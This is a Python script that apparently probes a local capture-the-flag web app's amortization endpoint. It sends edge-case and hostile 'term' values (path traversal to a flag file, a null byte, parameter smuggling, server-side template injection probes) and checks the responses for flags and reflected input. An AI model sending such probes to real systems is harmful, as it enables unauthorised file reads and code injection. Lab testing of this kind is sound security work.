import requests

TARGET = "http://127.0.0.1:32789/amortization"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}

tests = [
    ("negative", "-1"),
    ("zero", "0"),
    ("large", "99999"),
    ("float", "60.5"),
    ("string", "abc"),
    ("empty", ""),
    ("path_traverse", "../flag"),
    ("path_abs", "/flag"),
    ("null_byte", "60%00"),
    ("array", "60&term=1"),
    ("dict_key", "term[__class__]"),
    ("ssti_no_brace", "7*7"),
    ("expr_paren", "(7*7)"),
    ("math_only", "49"),
    ("config_plain", "config"),
    ("self_plain", "self"),
]

print("[*] Testing edge cases on /amortization?term=...")
for name, val in tests:
    try:
        url = f"{TARGET}?term={val}"
        r = requests.get(url, cookies=COOKIE, allow_redirects=False, timeout=5)
        snippet = r.text[:120].replace('\n', ' ').strip()
        flag_hit = "flag{" in r.text.lower() or "ctf{" in r.text.lower()
        print(f"  {name:<18} term={val:<20} -> {r.status_code} len={len(r.text):<6} flag={flag_hit} | {snippet}")
    except Exception as e:
        print(f"  {name:<18} ERROR: {e}")

# Also test if term value is reflected anywhere in response (reflected XSS/SSTI check)
print("\n[*] Checking reflection of term value in response...")
for val in ["UNIQUE_MARKER_XYZ", "60", "{{7*7}}"]:
    try:
        r = requests.get(f"{TARGET}?term={val}", cookies=COOKIE, timeout=5)
        reflected = val in r.text
        print(f"  term={val:<25} reflected={reflected}")
    except:
        pass

print("\n[*] Done.")
